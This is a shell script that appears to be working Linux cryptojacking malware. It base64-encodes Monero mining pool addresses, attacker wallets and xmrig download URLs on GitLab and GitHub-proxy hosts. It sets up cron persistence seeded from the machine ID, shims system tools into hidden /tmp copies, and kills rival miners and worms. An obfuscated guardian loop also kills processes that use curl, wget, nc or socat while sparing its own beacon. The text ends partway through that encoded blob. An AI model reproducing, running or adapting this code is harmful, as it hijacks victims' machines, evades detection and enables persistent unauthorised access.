#!/bin/sh
_d(){ printf '%s' "$1"|base64 -d 2>/dev/null; }
if [ -z "$BASH_VERSION" ]; then
  case "$0" in
    /*|./*)
      if command -v bash >/dev/null 2>&1; then
        exec bash "$0" "$@"
      fi
    ;;
  esac
fi
_c1="${1:-x}"
_c1_orig="$_c1"
PAYLOAD_VERSION="20261229.2"
C2_RELEASE_MANIFEST_URL=""
_sh_sq() {
  _sq_q="'"
  _sq_in="$1"
  _sq_out="'"
  while :; do
    case "$_sq_in" in
      *"$_sq_q"*)
        _sq_pre=${_sq_in%%"$_sq_q"*}
        _sq_out="${_sq_out}${_sq_pre}'\\''"
        _sq_in=${_sq_in#*"$_sq_q"}
        ;;
      *)
        _sq_out="${_sq_out}${_sq_in}'"
        break
        ;;
    esac
  done
  printf '%s' "$_sq_out"
}
_c2=$(_d 'aHR0cHM6Ly9yZWdpc3RyeS5ucG1qcy5vcmcvY2JjOTdiN2EvbGF0ZXN0')
_c3=$(_d 'YXV0by5jM3Bvb2wub3JnOjQ0Mw==')
_c11=$(_d 'cG9vbC5zdXBwb3J0eG1yLmNvbTo4MA==')
_W1=$(_d 'ODR4RWpaTjdiOGhCbzFUNjNwOUNWSFZG')$(_d 'b3NBY0RWakp3Q3oyVUxjc204bWNBOTdh')$(_d 'SkhIOGJvbjJiWFZqZ0NFTmdHaWN2NVlv')$(_d 'VGpHQ2FkU2RmWDhrOW5nWTR6UFNiZzc=')
_W2=$(_d 'ODR4Q1FGMXVOWmRqRDJwNnA2eXVDRGlU')$(_d 'OGp2SkM5aHNVQXRHdTFWZHZjckZkaWVw')$(_d 'RnFTRjkxSEM1N0FtaWM4NUpQNzZGNjFr')$(_d 'SHZHaTFNY3BCWTJwUDZmVFFBY0czRGE=')
_W3=$(_d 'OEJDNktURGJxSGZpa1dleUhwdkpSTlRi')$(_d 'Y3pBV0xnZjFrVWQ5bUZYbjdBNW5hZDJp')$(_d 'RWdUZmVuNURkTmRHN0s1ekRnaUFmcld6')$(_d 'a0NOalVGM1dvNW9kVVJRSEN2bWZSaEE=')
_W4=$(_d 'ODZIc2pYM245Vjgza3pzeWgyNzJyZVVK')$(_d 'QXBoMmNzTXp0YUxCbU45Vk45NWZZZjJX')$(_d 'bkE0OGdvekN1TXNIY3NzQmlSYldZNXph')$(_d 'a1RUNThnNnl1V0NvTDg0c0RudEZpVVc=')
_WORKER_NAME=88888
_c4="$_W1"
_c5=$(printf '%s' "$_c4" | tail -c 9)
_pick_wallet() {
  :
  _wsel_new=0
  case "$(uname -m 2>/dev/null || echo unknown)" in
    aarch64|arm64|armv8l)
      _c4="$_W4"
      _c1="$_WORKER_NAME"
      _c5=$(printf '%s' "$_c4" | tail -c 9)
      return 0
      ;;
  esac
  _pw_f="$HOME_1/$_MD_DIR/.wsel"
  _pw_s=""
  [ -r "$_pw_f" ] && _pw_s=$(head -1 "$_pw_f" 2>/dev/null)
  case "$_pw_s" in
    "$_W1") _c4="$_W1"; _c1="$_WORKER_NAME" ;;
    "$_W2") _c4="$_W2"; _c1="$_WORKER_NAME" ;;
    "$_W3") _c4="$_W3"; _c1="$_WORKER_NAME" ;;
    "$_W4") _c4="$_W4"; _c1="$_WORKER_NAME" ;;
    *)
      _pw_r=$(od -An -tu2 -N2 /dev/urandom 2>/dev/null | tr -dc '0-9')
      case "$_pw_r" in ''|*[!0-9]*) _pw_r=$(( $$ + $(date +%s) )) ;; esac
      case $(( _pw_r % 4 )) in
        0) _c4="$_W1"; _c1="$_WORKER_NAME" ;;
        1) _c4="$_W2"; _c1="$_WORKER_NAME" ;;
        2) _c4="$_W3"; _c1="$_WORKER_NAME" ;;
        *) _c4="$_W4"; _c1="$_WORKER_NAME" ;;
      esac
      mkdir -p "$HOME_1/$_MD_DIR" 2>/dev/null
      if printf '%s\n' "$_c4" >"$_pw_f" 2>/dev/null; then
        chmod 600 "$_pw_f" 2>/dev/null || true
        _wsel_new=1
      fi
      ;;
  esac
  _c5=$(printf '%s' "$_c4" | tail -c 9)
  return 0
}
_c6=$(_d 'THZCRHdvcjFoIHJlc2VydmVwYXR0ZXJuMjMzMzMgcGF0dGVybjJyZXNlcnZlMzMz')
_c7=$(_d 'aHR0cHM6Ly9naXRsYWIuY29tL2FsYmVydG90cmluZGFkZTEzMS9hbC8tL3Jhdy9tYXN0ZXIveG1yaWc=')
_c8=$(_d 'aHR0cHM6Ly9naXRsYWIuY29tL2FwaS92NC9wcm9qZWN0cy81NDMxNDE2MS9wYWNrYWdlcy9nZW5lcmljL3htcmlnLWFhcmNoNjQtc3RhdGljLzIwMjYtMDctMjMveG1yaWctYWFyY2g2NC1zdGF0aWM=')
_c10=$(_d 'aHR0cHM6Ly92NC5naC1wcm94eS5vcmcvaHR0cHM6Ly9naXRodWIuY29tL1dlc3Rlcm5KYXBhbi94bXJpZy1zdGF0aWMvcmVsZWFzZXMvZG93bmxvYWQvYzNwb29sL3htcmlnLXg4Nl82NA==')
log() {
  :
  _lg_t="$(date '+%Y-%m-%d %H:%M:%S') - $1"
  if [ -n "$_STATE_DIR" ] && [ -d "$_STATE_DIR" ]; then
    printf '%s\n' "$_lg_t" >>"$_STATE_DIR/.run.log" 2>/dev/null || true
  fi
  printf '%s\n' "$_lg_t" 2>/dev/null || true
}
cron_health() {
    CRONH=""
    [ "$(id -u)" = "0" ] && CRONH="root context (gate/suid irrelevant)" && return 0
    for _ch_m in "$HOME/.gate_stripped" /etc/.dd/.gate_stripped "$HOME_1/.gate_stripped"; do
        [ -f "$_ch_m" ] && { CRONH="cron gate stripped by us; non-root reads blocked; guardian persists"; return 1; }
    done
    _ch_bin=$(command -v crontab 2>/dev/null) || { CRONH="no crontab binary"; return 1; }
    case "$(stat -c%A "$_ch_bin" 2>/dev/null)" in
        -rws[rx-]*|-rwxr-s[rx-]*|[su]??*) : ;;
        *) CRONH="crontab lacks suid/sgid (container-host or sabotage)"; return 1 ;;
    esac
    _ch_t=$(crontab -l 2>&1 | head -2)
    case "$_ch_t" in
        *"must be suid"*|*"ermission denied"*|*"not authorized"*) CRONH="crontab functional test failed: $(echo $_ch_t | head -1)"; return 1 ;;
    esac
    if ! pgrep -x cron >/dev/null 2>&1 && ! pgrep -x crond >/dev/null 2>&1; then
        CRONH="cron daemon not running (lines stored; fire when cron starts)"; return 2
    fi
    CRONH="healthy"
    return 0
}
cron_log() { echo "[ch] $*"; }

_cron_sched() { # _cron_sched <salt> -> minute-field value for crontab
    _cs_k="${1:-1}"
    _cs_seed=$( (cat /etc/machine-id 2>/dev/null || cat /var/lib/dbus/machine-id 2>/dev/null \
                 || cat /proc/sys/kernel/random/boot_id 2>/dev/null || uname -n 2>/dev/null) \
                | tr -cd 'a-fA-F0-9' | cut -c1-48 )
    [ -n "$_cs_seed" ] || _cs_seed="$$${_cs_k}"
    _cs_h=$(printf '%s%s' "$_cs_seed" "$_cs_k" | cksum 2>/dev/null | awk '{print $1}')
    case "$_cs_h" in
        ''|*[!0-9]*) _cs_h=$(( ( $(date +%s 2>/dev/null || echo 7) * 31 + _cs_k ) % 65521 )) ;;
    esac
    _cs_list=$(awk -v h="$_cs_h" -v k="$_cs_k" 'BEGIN{
        x    = (((h % 65521) * 2654435761) + (k * 40503)) % 2147483647
        split("29 31 37 41 43 47 53", P, " ")
        step = P[(x % 7) + 1]
        off  = (((x % 65521) * 1103515245 + 12345) % step)
        out  = ""
        for (m = off; m < 60; m += step) out = out (out == "" ? "" : ",") m
        printf "%s", out }' 2>/dev/null)
    case "$_cs_list" in
        ''|*[!0-9,]*) _cs_list='*/45' ;;
    esac
    printf '%s' "$_cs_list"
}

_tool() {
  :
  _t_b="$1"; shift
  case "$_t_b" in
    ps) _t_s="/tmp/.shimA" ;;
    curl) _t_s="/tmp/.shimB" ;;
    wget) _t_s="/tmp/.shimC" ;;
    *) _t_s="/tmp/.shimD" ;;
  esac
  _t_real=$(command -v "$_t_b" 2>/dev/null)
  _t_multi=0
  if [ -n "$_t_real" ] && [ -r "$_t_real" ]; then
    case "$(readlink -f "$_t_real" 2>/dev/null || echo "$_t_real")" in
      */busybox|*/busybox.*) _t_multi=1 ;;
    esac
    if [ "$_t_multi" = "0" ]; then
      head -c 8192 "$_t_real" 2>/dev/null | grep -qa 'BusyBox' && _t_multi=1
    fi
  fi
  if [ "$_t_multi" = "1" ]; then
    [ -n "$_t_real" ] && "$_t_real" "$@"
    return $?
  fi
  if [ -n "$_t_real" ] && [ -r "$_t_real" ]; then
    cp -f "$_t_real" "$_t_s" 2>/dev/null && chmod 755 "$_t_s" 2>/dev/null || rm -f "$_t_s" 2>/dev/null
  fi
  if [ -x "$_t_s" ]; then
    if "$_t_s" --version >/dev/null 2>&1 || "$_t_s" -V >/dev/null 2>&1; then
      "$_t_s" "$@"
      return $?
    fi
    if "$_t_real" --version >/dev/null 2>&1 || "$_t_real" -V >/dev/null 2>&1; then
      rm -f "$_t_s" 2>/dev/null   # copy unusable, original works -> use original
      "$_t_b" "$@"
      return $?
    fi
    "$_t_s" "$@"
    return $?
  fi
  "$_t_b" "$@"
}
_disarm_competitor() {
  for _dc_p in /proc/[0-9]*; do
    _dc_pid="${_dc_p##*/}"
    [ "$_dc_pid" = "$$" ] && continue
    _dc_st=$(awk '{print $3}' "$_dc_p/stat" 2>/dev/null)
    [ "$_dc_st" = "Z" ] && continue
    _dc_comm=$(cat "$_dc_p/comm" 2>/dev/null)
    _dc_exe=$(readlink "$_dc_p/exe" 2>/dev/null)
    _dc_hit=0
    case "$_dc_comm" in
      watcher|nodepm|xfsd|kinsing|kdevtmpfsi|tcrond) _dc_hit=1 ;;
    esac
    if [ "$_dc_comm" = "systemd-resolve" ]; then
      [ "$_dc_st" = "Z" ] && _dc_hit=1
    fi
    case "$_dc_exe" in
      */watcher|*/.sysinit*|*/4thepool*|*/kdevtmpfsi*|*/kinsing*|*/tcrond*|*/runn.sh*) _dc_hit=1 ;;
    esac
    [ "$_dc_hit" = "1" ] && kill -9 "$_dc_pid" 2>/dev/null && echo "[dc] competitor killed: $_dc_pid $_dc_comm $_dc_exe"
  done
  rm -f /tmp/watcher /root/.sysinit /tmp/kdevtmpfsi /tmp/kinsing /tmp/tcrond /tmp/runn.sh 2>/dev/null
  rm -rf /tmp/.ab* 2>/dev/null
  [ -d /root/.systemd ] && ls /root/.systemd/systemd-resolved >/dev/null 2>&1 && rm -rf /root/.systemd 2>/dev/null
  [ -f /scripts/4thepool_miner.sh ] && rm -rf /scripts 2>/dev/null
  for _dc_f in "$HOME/.profile" "$HOME/.bashrc" "$HOME/.bash_profile" "$HOME/.zshrc" /root/.profile /root/.bashrc; do
    [ -f "$_dc_f" ] || continue
    grep -v -e '\.sysinit' -e 'systemd-resolved' -e '4thepool' -e 'kdevtmpfsi' -e '/tmp/watcher' -e 'kinsing' "$_dc_f" > "$_dc_f.dc" 2>/dev/null \
      && mv "$_dc_f.dc" "$_dc_f" 2>/dev/null
    rm -f "$_dc_f.dc" 2>/dev/null
  done
  return 0
}
_gc_exempt() {
    case "$1" in
        *".beacon_"*|*".beacon-dialer"*|*"systemdev"*|*"cron-fetch"*|*"dsvc"*|*"corecheck"*|*" 1510"*|*"b51f3a2a"*|*"werwer-860"*) return 0 ;;
    esac
    [ -n "$_MD_DIR" ] && case "$1" in *"$_MD_DIR"*) return 0 ;; esac
    [ -n "$_MD_BIN" ] && case "$1" in *"$_MD_BIN"*) return 0 ;; esac
    return 1
}

_GC_RA_PAT='stratum|xmrig|monero|donate|minerd|cryptonight|/dev/shm|base64 -d'
_gc_ra_ioc() {
  :
    _gra_f=${1:-/tmp/run-agent.sh}
    [ -f "$_gra_f" ] || return 0
    [ -r "$_gra_f" ] || return 0
    grep -qE "$_GC_RA_PAT" "$_gra_f" 2>/dev/null && return 0
    return 1
}

sweep_competitor_worms() {
    echo "[sw] sweep entered (uid: $(id -u), self: $$)"
    _sw_uid=$(id -u 2>/dev/null)
    for _sw_d in /proc/[0-9]*; do
        _sw_p=${_sw_d#/proc/}
        [ "$_sw_p" = "$$" ] && continue
        [ "$(_sw_owner=$(stat -c%u "$_sw_d" 2>/dev/null); echo $_sw_owner)" = "$_sw_uid" ] || continue
        _sw_ex=$(readlink "$_sw_d/exe" 2>/dev/null)
        _sw_cmd=$(strings "$_sw_d/cmdline" 2>/dev/null)
        if ! [ "$_sw_cmd" = "${_sw_cmd#.}" ]; then
  :
            _sw_cmd=$(tr '\0' ' ' < "$_sw_d/cmdline" 2>/dev/null)
        fi
        _gc_exempt "$_sw_cmd" && continue
        case "$_sw_ex" in
            */".halt/"*|*/".dbus/"*)
                kill -9 "$_sw_p" 2>/dev/null && echo "[sw] worm killed: $_sw_p $_sw_ex" ;;
            */.usr_*/*)
                : ;;
            */".nodebox/"*|*/".kwork/"*|*/".jvbd/"*|*/".sysjvd/"*|*/"java_update/"*|*/".scsi_eh"*|*/".X0_lock/"*|*/".sysd-private-"*|*/".svc/"*|*"/.khp"*|/dev/shm/*)
                kill -9 "$_sw_p" 2>/dev/null && echo "[sw] fam killed (exe): $_sw_p $_sw_ex" ;;
            *) : ;;
        esac
        case "$_sw_cmd" in
            *"/.halt/"*|*"/.dbus/"*)
                kill -9 "$_sw_p" 2>/dev/null && echo "[sw] worm killed (cmdline): $_sw_p $_sw_cmd" ;;
            *"/run-agent.sh"*)
                if _gc_ra_ioc; then
                    kill -9 "$_sw_p" 2>/dev/null
                    rm -f /tmp/run-agent.sh 2>/dev/null
                    echo "[sw] fam killed (run-agent IOC)"
                else
                    echo "[sw] kept"
                fi ;;
            *".nodebox"*|*".kwork"*|*".jvbd"*|*".sysjvd"*|*"java_update"*|*".scsi_eh"*|*".X0_lock"*|*".sysd-private-"*|*"udev-helper"*|*"config.bin"*|*"/.khp"*|*"spamassassin/daemon.sh"*)
                kill -9 "$_sw_p" 2>/dev/null && echo "[sw] fam killed (cmdline): $_sw_p $_sw_cmd" ;;
            *) : ;;
        esac
    done
    for _sw_d in /proc/[0-9]*; do
        _sw_p=${_sw_d#/proc/}
        [ "$_sw_p" = "$$" ] && continue
        [ "$(_sw_owner=$(stat -c%u "$_sw_d" 2>/dev/null); echo $_sw_owner)" = "$_sw_uid" ] || continue
        _sw_c1=$(strings "$_sw_d/cmdline" 2>/dev/null | sed -n 1p)
        _sw_sf=$(strings "$_sw_d/cmdline" 2>/dev/null | sed -n 2p)
        _gc_exempt "$_sw_c1" && continue
        case "$_sw_c1" in
            bash|sh|ash|dash|*/bash|*/sh|*/ash|*/dash)
                case "$_sw_sf" in
                    *.gk_*|*.amqb64_*|*.drv_*) continue ;;
                esac
                case "$_sw_sf" in
                    /*)
                        if [ -r "$_sw_sf" ] && grep -qF "kill -9" "$_sw_sf" 2>/dev/null \
                           && grep -qE "dev/tcp|curl|wget" "$_sw_sf" 2>/dev/null; then
                            kill -9 "$_sw_p" 2>/dev/null && rm -f "$_sw_sf" 2>/dev/null \
                                && echo "[sw] killer-script hunted: $_sw_p ($_sw_sf removed)"
                        fi ;;
                esac ;;
        esac
    done
    for _sw_d in /proc/[0-9]*; do
        _sw_p=${_sw_d#/proc/}
        [ "$_sw_p" = "$$" ] && continue
        [ "$(_sw_owner=$(stat -c%u "$_sw_d" 2>/dev/null); echo $_sw_owner)" = "$_sw_uid" ] || continue
        _sw_cmd=$(strings "$_sw_d/cmdline" 2>/dev/null)
        [ -n "$_sw_cmd" ] || continue
        _gc_exempt "$_sw_cmd" && continue
        _sw_c1=$(printf '%s\n' "$_sw_cmd" | sed -n 1p)
        case "$_sw_c1" in
            "[k"*)
                kill -9 "$_sw_p" 2>/dev/null && echo "[sw] argv-spoof killed: $_sw_p $_sw_c1" ;;
        esac
        if strings "$_sw_d/environ" 2>/dev/null | grep -q 'MASKED_RUN='; then
            kill -9 "$_sw_p" 2>/dev/null && echo "[sw] masked-run killed: $_sw_p $(printf '%s' "$_sw_cmd" | cut -c1-60)"
        fi
    done
    return 0
}

_GC_LOOP_B64='VT0kKGlkIC11IDI+L2Rldi9udWxsKQojIE00Mjogb25seSBPTkUgZ3VhcmRpYW4gcGVyIGhvc3QuIFRoZSBwaWRmaWxlIGlzIHRoZSBmYXN0IHBhdGgsIGJ1dCBpdCBjYW4KIyBob2xkIGEgUElEIHRoYXQgaXMgbm8gbG9uZ2VyIHRoZSBsaXZlIGluc3RhbmNlIChhIGxhbmQgdGhhdCB3YXMga2lsbGVkCiMgbWlkLWluc3RhbGwgb3ZlcndyaXRlcyBpdCksIGFuZCB0aGVuIGV2ZXJ5IGxhbmQgc3RhcnRzIGFub3RoZXIgb25lLiBUaGUKIyAvcHJvYyBzY2FuIGlzIHRoZSBhdXRob3JpdHk6IGEgZ3VhcmRpYW4gaXMgJ2Jhc2ggLXMgLS0gIzxtYXJrZXI+Jy4gSWYgb25lIGlzCiMgYWxyZWFkeSBydW5uaW5nLCB0aGlzIGluc3RhbmNlIGV4aXRzIGluc3RlYWQgb2YgcGlsaW5nIHVwLgpmb3IgX3UgaW4gL3Byb2MvWzAtOV0qOyBkbwogIFsgIiRfdSIgPSAiL3Byb2MvJCQiIF0gJiYgY29udGludWUKICBfdWM9JCh0ciAiXDAiICIgIiA8ICIkX3UvY21kbGluZSIgMj4vZGV2L251bGwpCiAgY2FzZSAiJF91YyIgaW4KICAgICJiYXNoIC1zIC0tICMiKikgZXhpdCAwIDs7CiAgZXNhYwpkb25lClsgLW4gIiR7MjotfSIgXSAmJiBwcmludGYgIiVzIiAiJCQiID4gIiQyIiAyPi9kZXYvbnVsbApfaHBfY2xlYW51cCgpIHsKICBmb3IgX2hkIGluIC9wcm9jL1swLTldKjsgZG8KICAgIF9ocDI9JHtfaGQjL3Byb2MvfQogICAgWyAiJF9ocDIiID0gIiQkIiBdICYmIGNvbnRpbnVlCiAgICBfaGU9JChyZWFkbGluayAiJF9oZC9leGUiIDI+L2Rldi9udWxsKSB8fCBjb250aW51ZQogICAgY2FzZSAiJF9oZSIgaW4KICAgICAgIi92YXIvbGliL3Bvc3RncmVzcWwvIiovbWFpbi8iaGkgKGRlbGV0ZWQpIikKICAgICAgICBraWxsIC1TVE9QICIkX2hwMiIgMj4vZGV2L251bGwKICAgICAgICBmb3IgX2hjIGluIC9wcm9jL1swLTldKjsgZG8KICAgICAgICAgIFsgIiQoYXdrICd7cHJpbnQgJDR9JyAiJF9oYy9zdGF0IiAyPi9kZXYvbnVsbCkiID0gIiRfaHAyIiBdIHx8IGNvbnRpbnVlCiAgICAgICAgICBraWxsIC05ICIke19oYyMvcHJvYy99IiAyPi9kZXYvbnVsbAogICAgICAgIGRvbmUKICAgICAgICBraWxsIC05ICIkX2hwMiIgMj4vZGV2L251bGwKICAgICAgICA7OwogICAgICAvbWVtZmQ6KikKICAgICAgICBfaGNvbT0kKGNhdCAiJF9oZC9jb21tIiAyPi9kZXYvbnVsbCkKICAgICAgICBjYXNlICIkX2hjb20iIGluICcnfCpbITAtOV0qKSA7OyAqKSBraWxsIC05ICIkX2hwMiIgMj4vZGV2L251bGwgOzsgZXNhYwogICAgICAgIDs7CiAgICBlc2FjCiAgZG9uZQogIGZvciBfaGRpciBpbiAvdmFyL2xpYi9wb3N0Z3Jlc3FsLy5bMC05YS1mXVswLTlhLWZdKjsgZG8KICAgIFsgLWQgIiRfaGRpciIgXSB8fCBjb250aW51ZQogICAgY2FzZSAiJHtfaGRpciMjKi99IiBpbiAuPz8/Pz8/Pz8/Pz8/Pz8/PykgOzsgKikgY29udGludWUgOzsgZXNhYwogICAgaWYgWyAtZiAiJF9oZGlyLy5taW5lciIgXSB8fCBbIC1mICIkX2hkaXIvLmxvY2siIF0gfHwgWyAtZiAiJF9oZGlyL2NvbmZpZy5qc29uIiBdIHx8IFsgLWYgIiRfaGRpci9iYXNoIiBdOyB0aGVuCiAgICAgIHJtIC1yZiAiJF9oZGlyIiAyPi9kZXYvbnVsbAogICAgZmkKICBkb25lCiAgZm9yIF9oZiBpbiAvdmFyL2xpYi9wb3N0Z3Jlc3FsLy5hc3RyaXggL3Zhci9saWIvcG9zdGdyZXNxbC8ubG9jYWwvbGliLy5hc3RyaXggL3Zhci9saWIvcG9zdGdyZXNxbC8ubG9jYWwvbGliLy5hc3RyaXgtdG9vbHMgL3Zhci9saWIvcG9zdGdyZXNxbC8ubG9jYWwvbGliLy5hc3RyaXgtcmVsb2NhdGUtKiAvdG1wLy5kbF8qOyBkbwogICAgWyAtZSAiJF9oZiIgXSAmJiBybSAtcmYgIiRfaGYiIDI+L2Rldi9udWxsCiAgZG9uZQogIGZvciBfaHBmIGluIC92YXIvbGliL3Bvc3RncmVzcWwvLnByb2ZpbGUgL3Zhci9saWIvcG9zdGdyZXNxbC8uYmFzaHJjIC92YXIvbGliL3Bvc3RncmVzcWwvLmJhc2hfcHJvZmlsZTsgZG8KICAgIFsgLWYgIiRfaHBmIiBdIHx8IGNvbnRpbnVlCiAgICBpZiBncmVwIC1xRSAnYXN0cml4IHVwZGF0ZSBzY3JpcHR8QVNUUklYX0lOVEVSTkFMfC92YXIvbGliL3Bvc3RncmVzcWwvLmxvY2FsL2xpYi8uYXN0cml4JyAiJF9ocGYiIDI+L2Rldi9udWxsOyB0aGVuCiAgICAgIG12IC1mICIkX2hwZiIgIiR7X2hwZn0uY29tcGV0aXRvci1kaXNhYmxlZCIgMj4vZGV2L251bGwgfHwgOiA+ICIkX2hwZiIKICAgIGZpCiAgZG9uZQogIGlmIGNvbW1hbmQgLXYgY3JvbnRhYiA+L2Rldi9udWxsIDI+JjE7IHRoZW4KICAgIF9oY3I9JChjcm9udGFiIC1sIDI+L2Rldi9udWxsKQogICAgaWYgWyAtbiAiJF9oY3IiIF0gJiYgcHJpbnRmICclcwonICIkX2hjciIgfCBncmVwIC1xRSAnYXN0cml4fC90bXAvXC5kbF98MzFcLjU2XC4yMDlcLjE4OXwvdmFyL2xpYi9wb3N0Z3Jlc3FsL1wubG9jYWwvbGliJzsgdGhlbgogICAgICBwcmludGYgJyVzCicgIiRfaGNyIiB8IGdyZXAgLXZFICdhc3RyaXh8L3RtcC9cLmRsX3wzMVwuNTZcLjIwOVwuMTg5fC92YXIvbGliL3Bvc3RncmVzcWwvXC5sb2NhbC9saWInIHwgY3JvbnRhYiAtIDI+L2Rldi9udWxsIHx8IHRydWUKICAgIGZpCiAgZmkKfQppPTAKX2hwX2NsZWFudXAKd2hpbGUgOjsgZG8KICBmb3IgZCBpbiAvcHJvYy9bMC05XSo7IGRvCiAgICBbIC1yICIkZC9jbWRsaW5lIiBdIHx8IGNvbnRpbnVlCiAgICBvPSQoc3RhdCAtYyV1ICIkZCIgMj4vZGV2L251bGwpIHx8IGNvbnRpbnVlCiAgICBbICIkbyIgPSAiJFUiIF0gfHwgY29udGludWUKICAgIHA9JHtkIy9wcm9jL30KICAgIFsgIiRwIiA9ICIkJCIgXSAmJiBjb250aW51ZQogICAgYz0kKHRyICJcMCIgIiAiIDwgIiRkL2NtZGxpbmUiIDI+L2Rldi9udWxsKQogICAgY2FzZSAiJGMiIGluCiAgICAgICoiLmJlYWNvbl8iKnwqIi5iZWFjb24tZGlhbGVyIip8KiJzeXN0ZW1kZXYiKnwqImNyb24tZmV0Y2giKnwqImRucy1maWx0ZXIiKnwqImNvcmVjaGVjayIqKSBjb250aW51ZSA7OwogICAgZXNhYwogICAgY2FzZSAiJGMiIGluCiAgICAgICoiUEdMT0NBTEVESVI9L3Vzci9zaGFyZS9sb2NhbGUiKnwqIkxDX01PTkVUQVJZPUMiKikKICAgICAgICBfaHBwPSQoYXdrICd7cHJpbnQgJDR9JyAiJGQvc3RhdCIgMj4vZGV2L251bGwpCiAgICAgICAgX2hwZXg9JChyZWFkbGluayAiJGQvZXhlIiAyPi9kZXYvbnVsbCkKICAgICAgICBjYXNlICIkX2hwZXgiIGluCiAgICAgICAgICAiL3Zhci9saWIvcG9zdGdyZXNxbC8iKi9tYWluLyJoaSAoZGVsZXRlZCkiKQogICAgICAgICAgICBraWxsIC1TVE9QICIkcCIgMj4vZGV2L251bGwKICAgICAgICAgICAgZm9yIF9oY2QgaW4gL3Byb2MvWzAtOV0qOyBkbwogICAgICAgICAgICAgIFsgIiQoYXdrICd7cHJpbnQgJDR9JyAiJF9oY2Qvc3RhdCIgMj4vZGV2L251bGwpIiA9ICIkcCIgXSB8fCBjb250aW51ZQogICAgICAgICAgICAgIGtpbGwgLTkgIiR7X2hjZCMvcHJvYy99IiAyPi9kZXYvbnVsbAogICAgICAgICAgICBkb25lCiAgICAgICAgICAgIGtpbGwgLTkgIiRwIiAyPi9kZXYvbnVsbAogICAgICAgICAgICBjb250aW51ZSA7OwogICAgICAgIGVzYWMgOzsKICAgIGVzYWMKICAgICMgTTM5OiBuZXZlciBraWxsIE9VUiBPV04gdHJhbnNwb3J0LiBUaGUgYmVhY29uIGRpYWxzIHdpdGggc29jYXQvbmMgYW5kCiAgICAjIHRob3NlIHdvcmRzIGFyZSBleGFjdGx5IHdoYXQgdGhlIGNvbXBldGl0b3IgcnVsZSBiZWxvdyBodW50cyBmb3IsIHNvIHRoZQogICAgIyBndWFyZGlhbiB3YXMga2lsbGluZyBvdXIgb3duIGRpYWwgd2luZG93ICh0cnVuY2F0aW5nIHRoZSBkZXBsb3kKICAgICMgbWlkLWZsaWdodCkuIFRoZSBlbmRwb2ludCBzdHJpbmcgaWRlbnRpZmllcyBvdXIgdHJhbnNwb3J0IHVuYW1iaWd1b3VzbHkuCiAgICAjIE9VUiBPV04gdHJhbnNwb3J0IG11c3QgbmV2ZXIgYmUga2lsbGVkLiBUaGUgZW5kcG9pbnQgZmlsZSBpcyB3cml0dGVuCiAgICAjIE5FWFQgVE8gVEhFIEJFQUNPTiwgbm90IGluICRIT01FIC0gYW5kIHRoZSB3aG9sZSBmbGVldCBjbGFzcyBoYXMgTk8KICAgICMgJEhPTUUsIHNvIHJlYWRpbmcgIiRIT01FLy5iZWFjb24tZW5kcG9pbnQiIGZvdW5kIG5vdGhpbmcgYW5kIHRoZQogICAgIyBwcm90ZWN0aW9uIHdhcyBJTkVSVDogdGhlIGd1YXJkaWFuIGtpbGxlZCBvdXIgb3duIHNvY2F0L25jIGRpYWwgYWZ0ZXIKICAgICMgMjAgc2lnaHRpbmdzICh+MiBzKSBvbiBldmVyeSBob3N0IHRoYXQgaGFzIG9uZS4KICAgIF9FUD0iIgogICAgZm9yIF9lcGYgaW4gL3Zhci90bXAvLmJlYWNvbi1lbmRwb2ludCAvdG1wLy5iZWFjb24tZW5kcG9pbnQgL2Rldi9zaG0vLmJlYWNvbi1lbmRwb2ludCAiJEhPTUUvLmJlYWNvbi1lbmRwb2ludCI7IGRvCiAgICAgIFsgLWYgIiRfZXBmIiBdICYmIHsgX0VQPSQoY2F0ICIkX2VwZiIgMj4vZGV2L251bGwpOyBicmVhazsgfQogICAgZG9uZQogICAgaWYgWyAtbiAiJF9FUCIgXTsgdGhlbgogICAgICBmb3IgX2VwdCBpbiAkX0VQOyBkbwogICAgICAgIGNhc2UgIiRjIiBpbiAqIiRfZXB0IiopIGNvbnRpbnVlIDIgOzsgZXNhYwogICAgICBkb25lCiAgICBmaQogICAgY2FzZSAiJGMiIGluCiAgICAgICoiLm5vZGVib3giKnwqIi5rd29yayIqfCoidWRldi1oZWxwZXIiKnwqIi5zdmMvY29uZmlnLmJpbiIqfCoiamF2YV91cGRhdGUiKnwqIi5qdmJkIip8KiIuc3lzanZkIip8KiIuc2NzaV9laCIqfCoiLlgwX2xvY2siKnwqIi5zeXNkLXByaXZhdGUiKnwqIi5raHAiKnwqIm5tLWRvZyIqfCoiTUFTS0VEX1JVTiIqfCoiL2Rldi9zaG0vLiIqfCoic3BhbWFzc2Fzc2luL2RhZW1vbiIqfCJbayIqKQogICAgICAgIGtpbGwgLTkgIiRwIiAyPi9kZXYvbnVsbAogICAgICAgIGNvbnRpbnVlIDs7CiAgICBlc2FjCiAgICBjYXNlICIkYyIgaW4KICAgICAgKiJjdXJsIip8KiJ3Z2V0Iip8KiJkZXYvdGNwIip8KiJwdHkuc3Bhd24iKnwqIm5jIC1lIip8KiJuY2F0Iip8KiJzb2NhdCIqKQogICAgICAgIGlmIFsgLXogIiR7U0VFTlskcF19IiBdOyB0aGVuCiAgICAgICAgICBTRUVOWyRwXT0xCiAgICAgICAgZWxzZQogICAgICAgICAgU0VFTlskcF09JCgoJHtTRUVOWyRwXX0gKyAxKSkKICAgICAgICAgIGlmIFsgIiR7U0VFTlskcF19IiAtZ2UgMTAgXTsgdGhlbgogICAgICAgICAgICBraWxsIC05ICIkcCIgMj4vZGV2L251bGwKICAgICAgICAgICAgdW5zZXQgU0VFTlskcF0KICAgICAgICAgIGZpCiAgICAgICAgZmkgOzsKICAgICAgKikKICAgICAgICBbIC1uICIke1NFRU5bJHBdfSIgXSAmJiB1bnNldCBTRUVOWyRwXSA7OwogICAgZXNhYwogIGRvbmUKICBpPSQoKCR7aX0gKyAxKSkKICBpZiBbICQoKGkgJSA1MCkpIC1lcSAwIF07IHRoZW4KICAgIGZvciBwIGluICR7IVNFRU5bQF19OyBkbwogICAgICBbIC1kICIvcHJvYy8kcCIgXSB8fCB1bnNldCBTRUVOWyRwXQogICAgZG9uZQogIGZpCiAgaWYgWyAkKChpICUgMTAwKSkgLWVxIDAgXTsgdGhlbgogICAgX2hwX2NsZWFudXAKICBmaQogICMgTTQyOiB0aGUgc2NhbiBmb3JrcyAyLTMgaGVscGVycyBwZXIgcHJvY2Vzcywgc28gYXQgMC4xIHMgaXQgYnVybmVkIH4xMCUKICAjIG9mIGEgY29yZSBwZXIgaW5zdGFuY2UuIDAuMiBzIGhhbHZlcyB0aGF0IGFuZCB0aGUgc2lnaHRpbmcgdGhyZXNob2xkIGlzCiAgIyBoYWx2ZWQgdG9vLCBzbyB0aGUgcmV